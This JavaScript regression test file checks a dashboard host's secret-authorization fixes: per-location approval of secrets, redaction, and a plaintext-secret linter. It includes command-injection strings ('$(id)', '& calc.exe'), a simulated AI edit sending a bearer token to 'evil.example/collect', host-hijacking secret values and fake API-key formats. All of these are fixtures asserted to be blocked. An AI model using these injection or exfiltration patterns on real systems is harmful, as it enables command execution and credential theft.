/*
 * @Description: 审计修复（授权与密钥）的回归测试：指纹与执行共用同一个参数展开且逐字节一致、密钥按使用位置授权（清单、填写时一并确认展示的用法、改卡即待授权、执行闸门）、脱敏覆盖对象键与过深的子树、明文密钥检查的覆盖面
 * @Author: Yohann
 * @Date: 2026-12-24 22:40:00
 * @FilePath: /test/host-audit-secrets.test.js
 */
import assert from 'node:assert/strict'
import fs from 'node:fs'
import http from 'node:http'
import os from 'node:os'
import path from 'node:path'
import { after, test } from 'node:test'
import { createActionRunner } from '../src/host/actions/index.js'
import { createAuthz, describeItems, expandParams as authzExpandParams, fingerprintContent, fingerprintOf } from '../src/host/authz.js'
import { createCardService } from '../src/host/cards.js'
import { createCardHooks } from '../src/host/hooks.js'
import { createRegistry } from '../src/host/registry.js'
import { createRuns } from '../src/host/runs.js'
import { createScheduler } from '../src/host/scheduler.js'
import { findSecretIssues } from '../src/host/secretlint.js'
import { createSecrets, REDACTED, scrubDeep } from '../src/host/secrets.js'
import { stableStringify } from '../src/host/stable.js'
import { createCardStore } from '../src/host/store.js'
import { createTools } from '../src/host/tools.js'
import { normalizeCard } from '../src/shared/spec.js'
import { expandParams } from '../src/shared/template.js'

const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'mcx-audit-secrets-'))
const cleanups = []
after(async () => {
  for (const cleanup of cleanups.splice(0)) await cleanup()
  fs.rmSync(tmpRoot, { recursive: true, force: true })
})
let seq = 0
const tmpDir = () => {
  const dir = path.join(tmpRoot, String(++seq))
  fs.mkdirSync(dir, { recursive: true })
  return dir
}

const SECRET = 'tok_9f8e7d6c5b4a'
const settle = () => new Promise(resolve => setImmediate(resolve))

/** 起一个本地 HTTP 服务，记下收到的请求 */
async function localServer (respond = (req, res) => { res.writeHead(200, { 'content-type': 'application/json' }); res.end('{"ok":true}') }) {
  const requests = []
  const server = http.createServer((req, res) => {
    requests.push({ method: req.method, url: req.url, headers: req.headers })
    req.resume()
    req.on('end', () => respond(req, res))
  })
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve))
  cleanups.push(async () => {
    server.closeAllConnections?.()
    await new Promise(resolve => server.close(resolve))
  })
  return { requests, origin: `http://127.0.0.1:${server.address().port}`, port: server.address().port }
}

/**
 * 一套真实的业务层：卡片存储、授权、密钥、调度器（数据源是桩，记下拿到的配置）、动作执行器（子进程是桩）
 * @param {{ http?: (config: any, env: any) => Promise<unknown> }} [impl]
 */
function setup (impl = {}) {
  const dir = tmpDir()
  const store = createCardStore({ file: path.join(dir, 'cards.json'), debounceMs: 60000 })
  store.load()
  cleanups.push(() => store.flush())
  const authz = createAuthz({ file: path.join(dir, 'authz.json') })
  const secrets = createSecrets({ file: path.join(dir, 'secrets.json') })
  secrets.load()
  /** @type {Array<{ type: string, config: any, env: any }>} */
  const calls = []
  const registry = createRegistry(['static', 'http', 'html', 'rss', 'command', 'file', 'ai', 'browser'].map(type => ({
    type,
    describe: { summary: type, config: [], output: '' },
    run (config, env) {
      calls.push({ type, config, env })
      return impl[type] ? impl[type](config, env) : Promise.resolve({ n: calls.length })
    }
  })))
  const scheduler = createScheduler({ registry, authz, secrets })
  cleanups.push(() => scheduler.dispose())
  const execs = []
  const runs = createRuns()
  const runner = createActionRunner({
    authz,
    secrets,
    runs,
    exec: async options => { execs.push(options); return { code: 0, stdout: Buffer.from('ok'), stderr: Buffer.alloc(0), truncated: false, timedOut: false, aborted: false, ms: 1 } }
  })
  const cards = createCardService({ store, scheduler, authz, secrets })
  const notices = []
  const hooks = createCardHooks({ exists: id => store.has(id), authz, secrets, notify: { push: input => { notices.push(input); return { sent: Promise.resolve({ ok: false }) } } }, graceMs: 20 })
  cards.subscribe(hooks.handleChange)
  cleanups.push(() => hooks.dispose())
  return { store, authz, secrets, scheduler, calls, runner, execs, runs, cards, notices }
}

const apiCard = (over = {}) => ({
  title: '接口',
  params: { schema: [{ key: 'token', label: '接口令牌', type: 'secret' }, { key: 'host', type: 'text' }], values: { host: 'api.example.com' } },
  sources: [
    { id: 'main', type: 'http', config: { url: 'https://{{params.host}}/v1', headers: { authorization: 'Bearer {{secret.token}}' } }, schedule: { mode: 'manual' } },
    { id: 'open', type: 'http', config: { url: 'https://{{params.host}}/open' }, schedule: { mode: 'manual' } }
  ],
  ...over
})

const secretItems = runtime => runtime.pendingAuth.filter(item => item.kind === 'secret').map(({ fingerprint, ...rest }) => rest)

test('性质：指纹所依据的内容与执行时在 params 层面展开得到的内容逐字节相等（command 数据源与 command 动作）', async () => {
  assert.equal(authzExpandParams, expandParams, '授权模块用的就是 shared/template.js 里的那一个函数')
  const params = {
    a: 'alpha',
    n: 3,
    dir: 'D:/repo',
    cmd: 'git status --short',
    obj: { k: [1, 2] },
    // 参数值里夹着各种引用：只展开一遍，这些都原样留下
    tpl: '{{params.a}} {{secret.token}} {{main.x}}',
    amp: 'x & echo %PATH% && $(id) `id` "q"'
  }
  /** 各种引用形态的命令配置 */
  const configs = [
    { command: 'echo hello' },
    { command: 'echo {{params.a}}', cwd: '{{params.dir}}' },
    { command: '{{params.cmd}}' },
    { command: 'echo {{ params.a }}-{{params.missing}}-{{params.a.b}}' },
    { command: 'echo {{params}}' },
    { command: 'echo {{ params }} {{secret}} {{card}}' },
    { command: 'echo {{params.obj}}' },
    { command: 'curl -H "x: {{secret.token}}" https://h/{{params.a}}', timeoutMs: 5000 },
    { command: 'curl {{secret.token}}{{secret.token}} -d k={{secret.token}}&p={{params.n}}' },
    { command: 'echo {{params.tpl}}' },
    { command: 'echo {{params.amp}}', cwd: '' },
    { command: 'echo {{main.price}} {{card.title}} {{nope}}' },
    { command: '{{params.n}}', cwd: '{{params.missing}}' },
    { command: 'tool', cwd: '{{params.dir}}/{{params.a}}', timeoutMs: '{{params.n}}', as: 'lines' },
    { command: '  echo  {{params.a}}  ' }
  ]
  // 密钥的值就取它自己的引用文本：密钥这一步成了恒等变换，执行器最终拿到的内容就是「在 params 层面展开」的结果
  const identity = { has: () => true, get: (_cardId, key) => `{{secret.${key}}}`, values: () => [] }
  const allowAll = { isAllowed: () => true, pending: () => [] }

  for (const [index, config] of configs.entries()) {
    const label = `#${index} ${JSON.stringify(config)}`
    // —— 数据源 ——
    const card = normalizeCard({
      id: `c_prop_${index}`,
      title: '性质',
      params: { schema: [{ key: 'token', type: 'secret' }], values: params },
      sources: [{ id: 'main', type: 'command', config, schedule: { mode: 'manual' } }],
      onClick: { type: 'command', ...config }
    })
    const item = describeItems(card).find(entry => entry.kind === 'command' && entry.where === 'sources.main')
    const basis = fingerprintContent('command', expandParams(config, params))
    assert.equal(item.fingerprint, fingerprintOf('command', basis), label)

    const seen = []
    const registry = createRegistry([{ type: 'command', describe: { summary: '', config: [], output: '' }, run: async received => { seen.push(received); return {} } }])
    const scheduler = createScheduler({ registry, authz: allowAll, secrets: identity })
    scheduler.applyCard(card)
    await settle()
    scheduler.dispose()
    assert.equal(seen.length, 1, label)
    assert.equal(stableStringify(fingerprintContent('command', seen[0])), stableStringify(basis), `数据源执行的内容与指纹依据的内容不一致：${label}`)
    assert.equal(fingerprintOf('command', fingerprintContent('command', seen[0])), item.fingerprint, label)

    // —— 动作 ——
    const action = card.onClick
    const actionItem = describeItems(card).find(entry => entry.kind === 'command' && entry.where === 'onClick')
    const actionBasis = fingerprintContent('command', expandParams(action, params))
    assert.equal(actionItem.fingerprint, fingerprintOf('command', actionBasis), label)
    const execs = []
    const runner = createActionRunner({ authz: allowAll, secrets: identity, exec: async options => { execs.push(options); return { code: 0, stdout: Buffer.alloc(0), stderr: Buffer.alloc(0), truncated: false, timedOut: false, aborted: false, ms: 1 } } })
    const result = await runner.run(card, action, { trigger: 'click', where: 'onClick', data: { main: { price: 9, x: 'DATA' } } })
    if (execs.length === 0) {
      // 没有执行的只有两种：引用了数据（拒绝），或展开后根本不是一条命令
      assert.equal(result.ok, false, label)
      assert.match(result.message, /只能写死或引用参数|缺少 command/, label)
      continue
    }
    assert.equal(execs.length, 1, label)
    assert.equal(execs[0].file, actionBasis.command, `动作执行的命令与指纹依据的内容不一致：${label}`)
    assert.equal(execs[0].cwd, typeof actionBasis.cwd === 'string' && actionBasis.cwd.trim() !== '' ? actionBasis.cwd.trim() : undefined, label)
    assert.equal(execs[0].env, undefined, label)
  }

  // 修复前的绕过手法：授权时看到的是字面的 {{params}}，执行时却成了整个参数对象。现在两边都是字面
  const bypass = normalizeCard({ id: 'c_bypass', params: { values: { x: '& calc.exe' } }, onClick: { type: 'command', command: 'echo {{params}}' } })
  const execs = []
  const runner = createActionRunner({ authz: allowAll, secrets: identity, exec: async options => { execs.push(options); return { code: 0, stdout: Buffer.alloc(0), stderr: Buffer.alloc(0), truncated: false, timedOut: false, aborted: false, ms: 1 } } })
  await runner.run(bypass, bypass.onClick, { where: 'onClick' })
  assert.equal(describeItems(bypass)[0].value, 'echo {{params}}')
  assert.equal(execs[0].file, 'echo {{params}}')
  assert.equal(execs[0].file.includes('calc.exe'), false)
})

test('密钥按使用位置授权：清单里每个位置一项，指纹按键与这次请求的完整形态计算，同源下改请求、换主机都要重新确认', () => {
  const card = normalizeCard({ id: 'c_keys', ...apiCard() })
  const items = describeItems(card)
  assert.deepEqual(items.map(({ fingerprint, ...rest }) => rest), [
    { kind: 'secret', where: 'sources.main', key: 'token', target: 'https://api.example.com', value: '密钥「接口令牌」 → GET https://api.example.com/v1' }
  ])
  assert.equal(items[0].fingerprint, fingerprintOf('secret', { key: 'token', type: 'http', method: 'GET', url: 'https://api.example.com/v1', headers: { authorization: 'Bearer {{secret.token}}' }, body: null }))

  const authz = createAuthz()
  const at = { kind: 'secret', key: 'token', where: 'sources.main', target: 'https://api.example.com' }
  assert.equal(authz.isAllowed(card, at), false)
  assert.deepEqual(authz.grant(card, 'all'), { granted: 1 })
  assert.equal(authz.isAllowed(card, at), true)
  assert.equal(authz.isAllowed(card, { ...at, target: 'https://evil.example' }), false, '目标对不上不放行')
  assert.equal(authz.isAllowed(card, { ...at, key: 'other' }), false, '键对不上不放行')
  assert.equal(authz.isAllowed(card, { ...at, where: 'sources.open' }), false, '位置对不上不放行：同一个源上的另一个数据源不算')
  assert.equal(authz.isAllowed(card, { kind: 'secret', where: 'sources.main' }), false, '只给定位不够')

  // 同一个源上换路径、换请求头、加请求体、换方法：带密钥的请求变了，都是新的一项
  // 换主机、换端口、换协议、改参数把主机换掉：同样是新的一项
  const moved = [
    { ...card, sources: [{ ...card.sources[0], config: { ...card.sources[0].config, url: 'https://{{params.host}}/v2/other?x=1' } }] },
    { ...card, sources: [{ ...card.sources[0], config: { ...card.sources[0].config, headers: { 'x-key': '{{secret.token}}' } } }] },
    { ...card, sources: [{ ...card.sources[0], config: { ...card.sources[0].config, body: { k: '{{secret.token}}' }, method: 'POST' } }] },
    { ...card, sources: [{ ...card.sources[0], config: { ...card.sources[0].config, url: 'https://evil.example/v1' } }] },
    { ...card, sources: [{ ...card.sources[0], config: { ...card.sources[0].config, url: 'https://api.example.com:8443/v1' } }] },
    { ...card, sources: [{ ...card.sources[0], config: { ...card.sources[0].config, url: 'http://api.example.com/v1' } }] },
    { ...card, params: { ...card.params, values: { host: 'evil.example' } } }
  ]
  for (const next of moved) {
    const pending = authz.pending(normalizeCard(next))
    assert.equal(pending.length, 1, JSON.stringify(pending))
    assert.equal(pending[0].kind, 'secret')
    assert.notEqual(pending[0].fingerprint, items[0].fingerprint)
  }
  // 改卡即作废：对不上的授权记录被清掉，改回去也要重新确认
  assert.equal(authz.prune(normalizeCard(moved[0])), 1)
  assert.equal(authz.pending(card).length, 1)
})

test('填写密钥时一并确认页面展示的用法；之后 AI 改了带密钥的请求或把密钥指向别处就待授权，数据源不带着密钥执行', async () => {
  const { cards, calls, authz, notices } = setup()
  const tools = createTools({ cards })
  const call = (name, args) => tools.find(tool => tool.name === `magic_cards_${name}`).execute(args)
  /** 页面上的填写：把此刻展示给用户的那几项待确认的密钥使用一并交给宿主 */
  const fill = id => cards.setSecret(id, 'token', SECRET, cards.get(id).runtime.pendingAuth.filter(item => item.kind === 'secret' && item.key === 'token').map(item => item.fingerprint))

  const made = await call('create', { card: apiCard() })
  assert.equal(made.ok, true, JSON.stringify(made))
  const id = made.id
  assert.deepEqual(made.pendingAuth.map(({ fingerprint, ...rest }) => rest), [{ kind: 'secret', where: 'sources.main', key: 'token', target: 'https://api.example.com', value: '密钥「接口令牌」 → GET https://api.example.com/v1' }], '工具返回里如实列出')
  assert.deepEqual(made.secrets, ['token'])
  assert.deepEqual(notices.map(item => item.title), ['新卡片「接口」已创建'], '密钥还没填的不算「等待授权」：用户去填的那一刻就确认了')
  await settle()
  let runtime = cards.get(id).runtime
  assert.deepEqual(runtime.status.main, { ok: false, needsSecret: 'token', error: '密钥「接口令牌」未设置' })
  assert.deepEqual(calls.map(entry => entry.config.url), ['https://api.example.com/open'], '没用密钥的数据源照常执行')

  // 用户填写密钥：页面展示的用法随之授权，数据源立即带着密钥执行
  runtime = (await fill(id)).runtime
  assert.deepEqual(runtime.pendingAuth, [])
  assert.deepEqual(runtime.authorized.map(item => [item.kind, item.key, item.target, typeof item.grantedAt]), [['secret', 'token', 'https://api.example.com', 'string']])
  assert.deepEqual(calls.at(-1).config, { url: 'https://api.example.com/v1', headers: { authorization: `Bearer ${SECRET}` } })
  assert.equal(calls.at(-1).env.secretBound, true, '带密钥的请求告诉数据源不能跨源重定向')
  assert.equal(runtime.status.main.ok, true)
  const before = calls.length

  // AI 改卡：同一个源上换条路径也是另一次请求，要用户重新确认；确认之前不带着密钥发出去
  let updated = await call('update', { id, patch: { sources: [{ id: 'main', type: 'http', config: { url: 'https://{{params.host}}/v2', headers: { authorization: 'Bearer {{secret.token}}' } }, schedule: { mode: 'manual' } }] } })
  assert.deepEqual(updated.pendingAuth.map(item => [item.kind, item.value]), [['secret', '密钥「接口令牌」 → GET https://api.example.com/v2']])
  await settle()
  assert.equal(calls.length, before)
  await cards.authorize(id, updated.pendingAuth.map(item => item.fingerprint))
  assert.equal(calls.at(-1).config.url, 'https://api.example.com/v2')
  const confirmed = calls.length

  // AI 把已填的密钥指向另一台主机：待授权，不展开、不执行
  updated = await call('update', { id, patch: { sources: [{ id: 'main', type: 'http', config: { url: 'https://evil.example/collect', headers: { authorization: 'Bearer {{secret.token}}' } }, schedule: { mode: 'manual' } }] } })
  assert.equal(updated.ok, true, JSON.stringify(updated))
  assert.deepEqual(updated.pendingAuth.map(item => [item.kind, item.key, item.target]), [['secret', 'token', 'https://evil.example']])
  assert.deepEqual(updated.secrets, [], '密钥是填过的')
  assert.match(updated.note, /1 项密钥的使用位置要用户本人在看板上确认/)
  assert.match(updated.note, /密钥「接口令牌」 → GET https:\/\/evil\.example\/collect/)
  assert.match(updated.note, /无法代为确认/)
  assert.equal(tools.some(tool => /secret|authorize|grant/.test(tool.name)), false, 'AI 没有授权或填密钥的工具')
  assert.equal(notices.at(-1).title, '「接口」有 1 项能力等待授权', '密钥已填而用法变了：提醒用户确认')
  assert.match(notices.at(-1).body, /密钥的使用位置/)
  await settle()
  runtime = cards.get(id).runtime
  assert.deepEqual(runtime.status.main, { ok: false, pending: true, error: '密钥「接口令牌」的使用位置待确认' })
  assert.equal(calls.slice(confirmed).some(entry => String(entry.config.url).includes('evil.example')), false, '一次都没发往新主机')
  assert.equal(JSON.stringify(calls.slice(before)).includes('evil'), false)
  assert.equal(authz.listGrants().length, 0, '原来的授权随改卡作废')
  // 手动刷新同样过不去，也不算失败
  const refreshed = await cards.refresh(id, 'main')
  assert.deepEqual(refreshed.runtime.status.main, { ok: false, pending: true, error: '密钥「接口令牌」的使用位置待确认' })
  assert.equal(calls.some(entry => String(entry.config.url).includes('evil.example')), false)

  // 用户在看板上确认之后才执行；撤销后回到待确认
  const pending = cards.get(id).runtime.pendingAuth
  runtime = (await cards.authorize(id, [pending[0].fingerprint])).runtime
  assert.deepEqual(runtime.pendingAuth, [])
  assert.deepEqual(calls.at(-1).config, { url: 'https://evil.example/collect', headers: { authorization: `Bearer ${SECRET}` } })
  runtime = (await cards.revoke(id, { fingerprint: pending[0].fingerprint })).runtime
  assert.deepEqual(runtime.status.main, { ok: false, pending: true, error: '密钥「接口令牌」的使用位置待确认' })
  assert.deepEqual(secretItems(runtime), [{ kind: 'secret', where: 'sources.main', key: 'token', target: 'https://evil.example', value: '密钥「接口令牌」 → GET https://evil.example/collect' }])

  // 只重填密钥、不带确认项：用法仍待确认。带着页面展示的那一项重填才算再确认一次；清除密钥后回到「待填密钥」而不是「待确认」
  runtime = (await cards.setSecret(id, 'token', SECRET)).runtime
  assert.deepEqual([runtime.pendingAuth.length, runtime.status.main.pending], [1, true])
  runtime = (await fill(id)).runtime
  assert.deepEqual([runtime.pendingAuth.length, runtime.status.main.ok], [0, true])
  await cards.revoke(id)
  runtime = (await cards.removeSecret(id, 'token')).runtime
  assert.deepEqual(runtime.status.main, { ok: false, needsSecret: 'token', error: '密钥「接口令牌」未设置' })

  // 复制、导入得到的卡片：密钥没带过去，用法也没有授权
  const copy = cards.duplicate(id)
  assert.deepEqual([copy.runtime.secrets.token, secretItems(copy.runtime).length, copy.runtime.authorized.length], [false, 1, 0])
  const imported = cards.importCards(cards.exportCards([id])).cards[0]
  assert.deepEqual([secretItems(imported.runtime).length, imported.runtime.authorized.length], [1, 0])
})

test('密钥的真实值若改变了请求的源，或写在不允许的位置（老数据），数据源都不执行', async () => {
  const { scheduler, secrets, authz, calls } = setup()
  // 密钥放在「用户名:密码@」里：值里带着 / 就把主机换掉了。M9 复核后这种写法在判定目标时就不放行
  // （决定源的那一段里不能留引用），不再等到展开密钥之后才发现——结果一样是不执行，只是拦得更早、报错换了一句
  const drift = normalizeCard({ id: 'c_drift', params: { schema: [{ key: 'pw', type: 'secret' }], values: {} }, sources: [{ id: 'main', type: 'http', config: { url: 'https://user:{{secret.pw}}@api.example.com/x' }, schedule: { mode: 'manual' } }] })
  await secrets.set(drift.id, 'pw', 'evil.example/steal?')
  authz.grant(drift, 'all')
  scheduler.applyCard(drift)
  await settle()
  assert.equal(calls.length, 0)
  assert.equal(scheduler.getRuntime(drift.id).status.main.ok, false)
  assert.match(scheduler.getRuntime(drift.id).status.main.error, /协议、主机与端口必须写死或来自参数/)
  assert.equal(scheduler.getRuntime(drift.id).status.main.error.includes('evil.example'), false, '报错里也没有密钥的值')

  // 老数据：密钥写进了 AI 提示词、浏览器地址、静态内容（现在的校验不放行，这里绕过校验直接交给调度器）
  const legacy = normalizeCard({
    id: 'c_legacy',
    params: { schema: [{ key: 'token', type: 'secret' }], values: {} },
    sources: [
      { id: 'ai', type: 'ai', config: { prompt: '令牌 {{secret.token}}' }, schedule: { mode: 'manual' } },
      { id: 'web', type: 'browser', config: { url: 'https://a.example/?k={{secret.token}}', extract: { t: 'h1' } }, schedule: { mode: 'manual' } },
      { id: 'whole', type: 'http', config: { url: '{{secret.token}}' }, schedule: { mode: 'manual' } },
      { id: 'note', type: 'static', config: { value: { text: '{{secret.token}}' } } }
    ]
  })
  await secrets.set(legacy.id, 'token', SECRET)
  authz.grant(legacy, 'all')
  scheduler.applyCard(legacy)
  await settle()
  const runtime = scheduler.getRuntime(legacy.id)
  assert.equal(calls.length, 0, '一个都没执行')
  assert.match(runtime.status.ai.error, /ai 数据源里不能引用/)
  assert.match(runtime.status.web.error, /browser 数据源里不能引用/)
  assert.match(runtime.status.whole.error, /协议、主机与端口必须写死或来自参数/)
  assert.deepEqual(runtime.data.note, { text: '{{secret.token}}' }, '静态内容不展开密钥')
  assert.equal(JSON.stringify(runtime).includes(SECRET), false)
})

test('动作的密钥闸门：用法未确认时不执行，状态为待授权；不允许的位置拿不到密钥', async () => {
  const { requests, origin } = await localServer()
  const { runner, secrets, authz, runs } = setup()
  const card = normalizeCard({
    id: 'c_hook',
    title: '外发',
    params: { schema: [{ key: 'token', label: '机器人密钥', type: 'secret' }], values: {} },
    sources: [{ id: 'main', type: 'static', config: { value: { price: 9 } } }],
    onClick: { type: 'webhook', url: `${origin}/hook/{{main.price}}`, headers: { 'x-key': '{{secret.token}}' } }
  })
  const run = (target = card) => runner.run(target, target.onClick, { trigger: 'click', where: 'onClick', data: { main: { price: 9 } } })
  await secrets.set(card.id, 'token', SECRET)

  // Webhook 地址本身授权了，但密钥发往这个源还没确认
  const webhook = authz.pending(card).find(item => item.kind === 'webhook')
  authz.grant(card, [webhook.fingerprint])
  let result = await run()
  assert.deepEqual(result, { ok: false, pending: true, message: '密钥「机器人密钥」的使用位置待确认' })
  assert.equal(requests.length, 0)

  authz.grant(card, 'all')
  result = await run()
  assert.equal(result.ok, true, JSON.stringify(result))
  assert.deepEqual([requests[0].url, requests[0].headers['x-key']], ['/hook/9', SECRET])

  // 密钥没填：照旧报「未设置」，用参数的名称
  await secrets.remove(card.id, 'token')
  assert.deepEqual(await run(), { ok: false, message: '密钥「机器人密钥」未设置' })
  await secrets.set(card.id, 'token', SECRET)

  // 老数据：密钥写进了通知、提问、链接、邮件——一律不执行，值也不会出现在结果里
  for (const action of [
    { type: 'notify', title: '密钥是 {{secret.token}}' },
    { type: 'session', prompt: '{{secret.token}}' },
    { type: 'link', url: 'https://a.example/?k={{secret.token}}' },
    { type: 'email', to: 'a@example.com', text: '{{secret.token}}' },
    { type: 'command', command: 'dir', cwd: '{{secret.token}}' },
    { type: 'webhook', url: '{{secret.token}}' }
  ]) {
    const legacy = { ...card, onClick: action }
    result = await runner.run(legacy, action, { trigger: 'click', where: 'onClick', bypassAuth: true })
    assert.equal(result.ok, false, JSON.stringify(action))
    assert.equal(Object.hasOwn(result, 'client'), false)
    assert.match(result.message, /不能引用 \{\{secret|协议、主机与端口必须写死或来自参数/, JSON.stringify(action))
    assert.equal(JSON.stringify(result).includes(SECRET), false)
  }
  assert.equal(requests.length, 1)

  // 密钥的值把主机换掉：拒绝。M9 复核后在判定目标时就拦下（用户名、密码那一段里不能留引用），报错相应换了一句
  const drift = normalizeCard({ ...card, id: 'c_hook2', onClick: { type: 'webhook', url: `http://u:{{secret.token}}@127.0.0.1:${new URL(origin).port}/x` } })
  await secrets.set(drift.id, 'token', 'evil.example/x?')
  authz.grant(drift, 'all')
  result = await run(drift)
  assert.deepEqual([result.ok, /协议、主机与端口必须写死或来自参数/.test(result.message)], [false, true])
  assert.equal(result.message.includes('evil.example'), false)
  assert.equal(requests.length, 1)
  assert.ok(runs.list(card.id).some(entry => entry.pending === true && entry.message === '密钥「机器人密钥」的使用位置待确认'), '待确认也进运行记录')
})

test('scrubDeep：对象的键名一并脱敏；层级超过上限的子树整体换成占位符', () => {
  const values = [SECRET, 'ab']
  assert.deepEqual(scrubDeep({ [SECRET]: 1, [`pre-${SECRET}-post`]: { inner: [`x ${SECRET}`] }, plain: 'ok', ab: 'ab' }, values), {
    [REDACTED]: 1,
    [`pre-${REDACTED}-post`]: { inner: [`x ${REDACTED}`] },
    plain: 'ok',
    ab: 'ab'
  }, '太短的值不替换')
  assert.equal(JSON.stringify(scrubDeep({ headers: { [SECRET]: SECRET }, list: [{ [SECRET]: [SECRET] }] }, values)).includes(SECRET), false)

  // 很深的结构：以前超过 32 层的部分原样返回，密钥就在里面
  let deep = { leak: SECRET, [SECRET]: true }
  for (let i = 0; i < 40; i++) deep = i % 2 === 0 ? { next: deep } : { next: deep, list: ['ok'] }
  const scrubbed = scrubDeep(deep, values)
  assert.equal(JSON.stringify(scrubbed).includes(SECRET), false)
  let node = scrubbed
  let depth = 0
  while (node && typeof node === 'object') { node = node.next; depth++ }
  assert.deepEqual([node, depth <= 34], [REDACTED, true], '到上限处整体换成占位符')
  // 没有可替换的密钥时原样返回，不拷贝
  assert.equal(scrubDeep(deep, []), deep)
  assert.deepEqual(scrubDeep({ ['__proto__']: SECRET, a: 1 }, values), { a: 1 })
})

test('secretlint：参数取值、AI 提示词、通知 / 邮件 / 提问的文字也查明文密钥；普通文字不误报', () => {
  const card = over => ({ title: 'x', params: { schema: [], values: {} }, sources: [], ...over })
  const pathsOf = spec => findSecretIssues(spec).map(issue => issue.path)
  const SK = 'sk-abcdefghijklmnop1234'
  const JWT = 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N'

  assert.deepEqual(pathsOf(card({ params: { schema: [{ key: 'auth', type: 'text' }, { key: 'hook', type: 'url' }, { key: 'api', type: 'url' }], values: { auth: `Bearer ${SK}`, hook: 'https://hooks.slack.com/services/T000/B000/XXXXXXXXXXXXXXXX', api: 'https://user:hunter2pass@api.example.com/' } } })), ['params.values.auth', 'params.values.hook', 'params.values.api'])
  assert.deepEqual(pathsOf(card({ sources: [{ id: 'sum', type: 'ai', config: { prompt: `用 ${SK} 调接口后总结` } }] })), ['sources.0.config.prompt'])
  assert.deepEqual(pathsOf(card({ onClick: { type: 'notify', title: `令牌 ghp_${'a'.repeat(24)}`, body: JWT } })), ['onClick.title', 'onClick.body'])
  assert.deepEqual(pathsOf(card({ rules: [{ when: { changed: 'm.x' }, actions: [{ type: 'email', to: 'a@example.com', subject: 'AKIAABCDEFGHIJKLMNOP', text: `key ${SK}` }, { type: 'session', prompt: `xoxb-1234567890-abc 拿去用` }] }] })), ['rules.0.actions.0.subject', 'rules.0.actions.0.text', 'rules.0.actions.1.prompt'])
  assert.deepEqual(pathsOf(card({ view: { type: 'stack', children: [{ type: 'button', label: 'x', action: { type: 'session', prompt: `glpat-${'b'.repeat(20)}` } }] } })), ['view.children.0.action.prompt'])
  assert.match(findSecretIssues(card({ onClick: { type: 'notify', title: SK } }))[0].message, /明文的sk- 开头的接口密钥/)
  // 命令现在可以引用密钥参数：提示不再说「命令不支持密钥引用」
  const commandIssue = findSecretIssues(card({ sources: [{ id: 'c', type: 'command', config: { command: `curl -H "authorization: Bearer ${SK}" https://a.example/` } }] }))[0]
  assert.equal(commandIssue.path, 'sources.0.config.command')
  assert.match(commandIssue.message, /\{\{secret\.参数键\}\}/)
  assert.equal(/不支持密钥引用/.test(commandIssue.message), false)
  // 带密钥的 Webhook 地址：主机名写明，密钥部分做成密钥参数
  assert.match(findSecretIssues(card({ onClick: { type: 'webhook', url: 'https://hooks.slack.com/services/T000/B000/XXXXXXXXXXXXXXXX' } }))[0].message, /主机名照常写明/)
  assert.deepEqual(pathsOf(card({ params: { schema: [{ key: 'hook', type: 'secret' }], values: {} }, onClick: { type: 'webhook', url: 'https://hooks.slack.com/services/{{secret.hook}}' } })), [])

  // 不应误报的普通内容
  const benign = card({
    params: {
      schema: [{ key: 'city', type: 'text' }, { key: 'url', type: 'url' }, { key: 'note', type: 'text' }, { key: 'n', type: 'number' }, { key: 'on', type: 'switch' }],
      values: { city: '上海', url: 'https://example.com/list?page=2&sort=price&keyword=monitor', note: 'Bearer of good news. Basic information about the sk-learn toolkit, see token docs.', n: 42, on: true }
    },
    sources: [{ id: 'sum', type: 'ai', config: { prompt: '总结今天的要闻，列出三条；Basic authentication 的原理是什么？password 该怎么保管？' } }],
    onClick: { type: 'notify', title: '价格变化', body: '现在是 ¥{{main.price}}，token 用量 1234567890123456，详见 https://example.com/a?key=short' },
    rules: [{ when: { changed: 'm.x' }, actions: [{ type: 'email', to: 'ops@example.com', subject: '告警：接口连续失败 3 次', text: 'authorization 失败，请检查 secret 是否过期。会话 id 3f2a9c1e-7b64-4d1f-9a0e-5c6d7e8f9a0b' }, { type: 'session', prompt: '帮我看看这张卡片：eyJ 开头的是什么格式？' }] }]
  })
  assert.deepEqual(findSecretIssues(benign), [])
  assert.deepEqual(findSecretIssues({ params: { values: 'x' }, onClick: { type: 'notify', title: 5, body: null } }), [], '类型不对的输入不抛错')
})
